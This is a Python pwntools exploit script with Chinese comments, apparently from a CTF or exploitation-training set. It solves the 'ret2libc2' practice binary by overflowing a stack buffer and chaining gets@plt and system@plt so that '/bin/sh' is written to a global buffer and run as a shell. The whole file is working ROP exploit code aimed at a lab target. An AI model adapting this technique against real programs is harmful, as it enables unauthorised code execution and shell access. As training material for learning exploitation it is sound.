#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc2：程序里只有 system@plt，没有 "/bin/sh" 字符串，但可控全局 buf2。
第一次溢出调用 gets(buf2) 写入 "/bin/sh"，再调用 system(buf2)。

  gets@plt   = 0x08048460
  system@plt = 0x08048490
  pop ebx; ret = 0x0804843d
  buf2       = 0x0804a080
"""
import os
import sys

from pwn import ELF, context, log, p32

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "common"))
from exp_common import start, verify_shell  # noqa: E402

OFFSET = 0x70


def main():
    context.log_level = "info"
    elf = ELF("./bin/ret2libc2", checksec=False)
    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    pop_ebx = 0x0804843D
    buf2 = elf.symbols["buf2"]
    log.info("gets@plt=%#x system@plt=%#x pop_ebx=%#x buf2=%#x",
             gets_plt, system_plt, pop_ebx, buf2)

    payload = b"A" * OFFSET
    payload += p32(gets_plt) + p32(pop_ebx) + p32(buf2)
    payload += p32(system_plt) + p32(0xDEADBEEF) + p32(buf2)

    p = start("ret2libc2", "ret2libc2")
    p.recvuntil(b"What do you think ?")
    p.sendline(payload)
    p.sendline(b"/bin/sh\x00")
    ok = verify_shell(p, "PWNED_ret2libc2")
    log.success("ret2libc2 %s", "成功" if ok else "失败")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
